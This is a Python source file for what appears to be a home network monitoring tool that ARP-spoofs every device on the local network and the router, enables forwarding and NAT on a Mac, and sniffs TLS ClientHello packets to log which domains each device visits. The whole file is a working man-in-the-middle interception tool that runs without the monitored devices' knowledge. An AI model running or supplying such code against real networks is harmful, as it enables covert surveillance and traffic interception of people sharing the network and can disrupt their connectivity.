#!/usr/bin/env python3
"""
Network Interceptor — ARP spoof + TLS SNI extraction.

Makes the Mac act as the network gateway so ALL traffic flows through it.
Extracts domain names from TLS ClientHello SNI fields — this catches
Instagram, TikTok, WhatsApp, games, and everything else regardless of
whether they use regular DNS, DNS-over-HTTPS, or hardcoded DNS servers.
"""

import threading
import time
import os
import sqlite3
import struct
import subprocess
from datetime import datetime
from collections import defaultdict

# Scapy imports
from scapy.all import (
    ARP, Ether, IP, TCP, Raw,
    sendp, srp, sniff, get_if_hwaddr, conf,
)

DB_PATH = os.path.join(os.path.dirname(__file__), "wifi_monitor.db")
CONFIG_PATH = os.path.join(os.path.dirname(__file__), "config.json")
INTERFACE = "en0"
MY_IP = None  # auto-detected
MY_MAC = None  # auto-detected

# Global state for stop/start control
_active = threading.Event()
_cleanup_fn = None  # set by start_arp_spoofer for stop_interceptor to call


def _get_gateway_ip():
    """Read gateway IP from config, fallback to 192.168.1.1."""
    try:
        import json
        with open(CONFIG_PATH) as f:
            return json.load(f).get("router_ip", "192.168.1.1")
    except Exception:
        return "192.168.1.1"

# Rate limiting: don't log the same domain for the same IP more than once per 30s
_sni_cache = {}  # (ip, domain) -> last_logged_timestamp
_sni_cache_lock = threading.Lock()
SNI_CACHE_TTL = 30  # seconds


def get_db():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn


def get_mac(ip):
    """Get MAC address for an IP via ARP request."""
    try:
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
            timeout=3, verbose=False, iface=INTERFACE,
        )
        if ans:
            return ans[0][1].hwsrc
    except Exception:
        pass
    return None


def arp_spoof(target_ip, target_mac, spoof_ip):
    """Send a single ARP reply to target, claiming we are spoof_ip."""
    pkt = Ether(dst=target_mac) / ARP(
        op=2,  # ARP reply
        pdst=target_ip,
        hwdst=target_mac,
        psrc=spoof_ip,
    )
    sendp(pkt, verbose=False, iface=INTERFACE)


def arp_restore(target_ip, target_mac, source_ip, source_mac):
    """Restore original ARP entry."""
    pkt = Ether(dst=target_mac) / ARP(
        op=2,
        pdst=target_ip,
        hwdst=target_mac,
        psrc=source_ip,
        hwsrc=source_mac,
    )
    sendp(pkt, count=5, verbose=False, iface=INTERFACE)


def extract_sni(raw_bytes):
    """Extract SNI hostname from TLS ClientHello raw bytes."""
    try:
        # TLS record: type(1) + version(2) + length(2) + handshake
        if len(raw_bytes) < 6:
            return None
        content_type = raw_bytes[0]
        if content_type != 0x16:  # Not a TLS handshake
            return None

        # Handshake header: type(1) + length(3) + ...
        handshake_type = raw_bytes[5]
        if handshake_type != 0x01:  # Not ClientHello
            return None

        # Skip: handshake header(4) + client_version(2) + random(32)
        pos = 5 + 4 + 2 + 32

        if pos >= len(raw_bytes):
            return None

        # Session ID
        session_id_len = raw_bytes[pos]
        pos += 1 + session_id_len

        if pos + 2 >= len(raw_bytes):
            return None

        # Cipher suites
        cipher_suites_len = struct.unpack("!H", raw_bytes[pos:pos + 2])[0]
        pos += 2 + cipher_suites_len

        if pos >= len(raw_bytes):
            return None

        # Compression methods
        compression_len = raw_bytes[pos]
        pos += 1 + compression_len

        if pos + 2 >= len(raw_bytes):
            return None

        # Extensions
        extensions_len = struct.unpack("!H", raw_bytes[pos:pos + 2])[0]
        pos += 2
        end = pos + extensions_len

        while pos + 4 < end and pos + 4 < len(raw_bytes):
            ext_type = struct.unpack("!H", raw_bytes[pos:pos + 2])[0]
            ext_len = struct.unpack("!H", raw_bytes[pos + 2:pos + 4])[0]
            pos += 4

            if ext_type == 0x0000:  # SNI extension
                if pos + 5 < len(raw_bytes):
                    # SNI list length(2) + type(1) + name_length(2)
                    sni_list_len = struct.unpack("!H", raw_bytes[pos:pos + 2])[0]
                    sni_type = raw_bytes[pos + 2]
                    sni_len = struct.unpack("!H", raw_bytes[pos + 3:pos + 5])[0]
                    if sni_type == 0 and pos + 5 + sni_len <= len(raw_bytes):
                        hostname = raw_bytes[pos + 5:pos + 5 + sni_len].decode("ascii", errors="ignore")
                        return hostname
                return None

            pos += ext_len

    except Exception:
        pass
    return None


def log_sni(client_ip, domain):
    """Log an SNI domain to the database (with rate limiting)."""
    if not domain or len(domain) < 3:
        return
    # Skip internal/noise
    if domain.endswith(".local") or domain.endswith(".arpa"):
        return
    if domain.startswith("_"):
        return

    now = time.time()
    cache_key = (client_ip, domain)

    with _sni_cache_lock:
        last = _sni_cache.get(cache_key, 0)
        if now - last < SNI_CACHE_TTL:
            return  # Already logged recently
        _sni_cache[cache_key] = now
        # Clean old entries periodically
        if len(_sni_cache) > 5000:
            cutoff = now - SNI_CACHE_TTL * 2
            expired = [k for k, v in _sni_cache.items() if v < cutoff]
            for k in expired:
                del _sni_cache[k]

    try:
        conn = get_db()
        conn.execute(
            "INSERT INTO dns_log (ts, client_ip, domain, query_type) VALUES (?,?,?,?)",
            (datetime.now().isoformat(), client_ip, domain, "SNI"),
        )
        conn.commit()
        conn.close()
    except Exception:
        pass


def packet_handler(pkt):
    """Process captured packets to extract TLS SNI."""
    if not _active.is_set():
        return
    try:
        if not pkt.haslayer(IP) or not pkt.haslayer(TCP) or not pkt.haslayer(Raw):
            return

        ip_layer = pkt[IP]
        tcp_layer = pkt[TCP]

        # Only interested in outgoing TLS connections (dst port 443)
        if tcp_layer.dport != 443:
            return

        client_ip = ip_layer.src
        # Only log local network clients (private IPs)
        if not (client_ip.startswith("192.168.") or client_ip.startswith("10.") or client_ip.startswith("172.")):
            return
        # Skip our own traffic (we already capture that via DNS)
        if client_ip == MY_IP:
            return

        raw_data = bytes(pkt[Raw].load)
        sni = extract_sni(raw_data)
        if sni:
            log_sni(client_ip, sni)

    except Exception:
        pass


def start_sni_sniffer():
    """Start sniffing TLS ClientHello packets for SNI extraction."""
    def _run():
        print("[SNI Sniffer] Capturing TLS handshakes on port 443...")
        try:
            sniff(
                iface=INTERFACE,
                filter="tcp dst port 443",
                prn=packet_handler,
                store=False,
            )
        except Exception as e:
            print(f"[SNI Sniffer] Error: {e}")

    t = threading.Thread(target=_run, daemon=True)
    t.start()


def start_arp_spoofer():
    """
    ARP spoof all devices on the network so traffic flows through us.
    This allows us to see TLS SNI from all devices.
    """
    global MY_IP, MY_MAC

    MY_MAC = get_if_hwaddr(INTERFACE)

    # Get our IP
    import socket
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.connect(("8.8.8.8", 80))
    MY_IP = s.getsockname()[0]
    s.close()

    gateway_mac = get_mac(_get_gateway_ip())
    if not gateway_mac:
        print("[ARP Spoofer] Cannot find gateway MAC — aborting")
        return

    print(f"[ARP Spoofer] Gateway: {_get_gateway_ip()} ({gateway_mac})")
    print(f"[ARP Spoofer] Us: {MY_IP} ({MY_MAC})")

    # Enable IP forwarding so we actually forward the traffic
    subprocess.run(["sysctl", "-w", "net.inet.ip.forwarding=1"], capture_output=True)

    # Set up NAT so forwarded packets have correct source
    nat_rules = f"""
nat on en0 from any to any -> (en0)
pass all
"""
    with open("/tmp/netsight_nat.conf", "w") as f:
        f.write(nat_rules)

    subprocess.run(["pfctl", "-ef", "/tmp/netsight_nat.conf"], capture_output=True)
    print("[ARP Spoofer] NAT + IP forwarding enabled")

    def _spoof_loop():
        while _active.is_set():
            try:
                # Discover devices via DHCP table (from our DB)
                try:
                    conn = get_db()
                    devices = conn.execute("SELECT ip, mac FROM devices").fetchall()
                    conn.close()
                    for d in devices:
                        if d["ip"] != MY_IP and d["ip"] != _get_gateway_ip():
                            known_targets[d["ip"]] = d["mac"]
                except Exception:
                    pass

                # Also try to discover via ARP scan
                try:
                    ans, _ = srp(
                        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=f"{_get_gateway_ip()}/24"),
                        timeout=2, verbose=False, iface=INTERFACE,
                    )
                    for _, rcv in ans:
                        ip = rcv.psrc
                        mac = rcv.hwsrc
                        if ip != MY_IP and ip != _get_gateway_ip():
                            known_targets[ip] = mac
                except Exception:
                    pass

                # Spoof each target
                for target_ip, target_mac in known_targets.items():
                    try:
                        # Tell target: "I am the gateway"
                        arp_spoof(target_ip, target_mac, _get_gateway_ip())
                        # Tell gateway: "I am the target"
                        arp_spoof(_get_gateway_ip(), gateway_mac, target_ip)
                    except Exception:
                        pass

            except Exception as e:
                print(f"[ARP Spoofer] Error: {e}")

            time.sleep(3)  # Re-spoof every 3 seconds
        # Loop ended — run cleanup
        _cleanup()

    # Shared dict so cleanup can see the targets discovered by _spoof_loop
    known_targets = {}

    # Cleanup handler
    def _cleanup():
        print("[ARP Spoofer] Restoring ARP tables...")
        for target_ip, target_mac in known_targets.items():
            try:
                arp_restore(target_ip, target_mac, _get_gateway_ip(), gateway_mac)
                arp_restore(_get_gateway_ip(), gateway_mac, target_ip, target_mac)
            except Exception:
                pass
        subprocess.run(["pfctl", "-d"], capture_output=True)  # disable NAT
        subprocess.run(["sysctl", "-w", "net.inet.ip.forwarding=0"], capture_output=True)
        print("[ARP Spoofer] ARP tables restored")

    global _cleanup_fn
    _cleanup_fn = _cleanup

    import atexit
    atexit.register(_cleanup)

    t = threading.Thread(target=_spoof_loop, daemon=True)
    t.start()


def start_interceptor():
    """Start the full interception pipeline: ARP spoof + SNI sniffer."""
    if _active.is_set():
        print("[Interceptor] Already running")
        return
    _active.set()
    print("[Interceptor] Starting network traffic interception...")
    start_arp_spoofer()
    time.sleep(2)  # Let ARP spoof establish
    start_sni_sniffer()
    print("[Interceptor] Full interception active — capturing ALL app traffic")


def stop_interceptor():
    """Stop interception: clear the flag so threads exit, cleanup restores ARP/NAT."""
    if not _active.is_set():
        print("[Interceptor] Already stopped")
        return
    _active.clear()
    print("[Interceptor] Stopping — restoring network...")
    # The spoof loop will call _cleanup when it sees the flag cleared.
    # But if it's sleeping, wait a bit and force cleanup.
    time.sleep(4)
    if _cleanup_fn:
        try:
            _cleanup_fn()
        except Exception:
            pass
    print("[Interceptor] Stopped")


def is_interceptor_active():
    return _active.is_set()
